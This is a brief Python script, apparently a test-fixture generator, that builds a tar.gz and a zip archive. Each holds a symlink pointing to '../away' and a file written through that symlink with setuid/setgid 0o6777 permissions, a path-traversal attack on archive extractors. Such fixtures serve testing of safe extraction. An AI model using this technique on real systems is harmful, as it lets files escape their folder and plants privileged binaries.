# two archives that want out of their folder: a link, and a file whose path goes through it
import io, stat, tarfile, zipfile
t = tarfile.open("bad.tar.gz", "w:gz")
l = tarfile.TarInfo("way"); l.type = tarfile.SYMTYPE; l.linkname = "../away"; t.addfile(l)
f = tarfile.TarInfo("way/evil"); f.size = 1; f.mode = 0o6777; t.addfile(f, io.BytesIO(b"x"))
t.close()
z = zipfile.ZipFile("bad.zip", "w")
l = zipfile.ZipInfo("way"); l.create_system = 3; l.external_attr = (stat.S_IFLNK | 0o777) << 16; z.writestr(l, "../away")
f = zipfile.ZipInfo("way/evil"); f.create_system = 3; f.external_attr = (stat.S_IFREG | 0o6777) << 16; z.writestr(f, "x")
z.close()
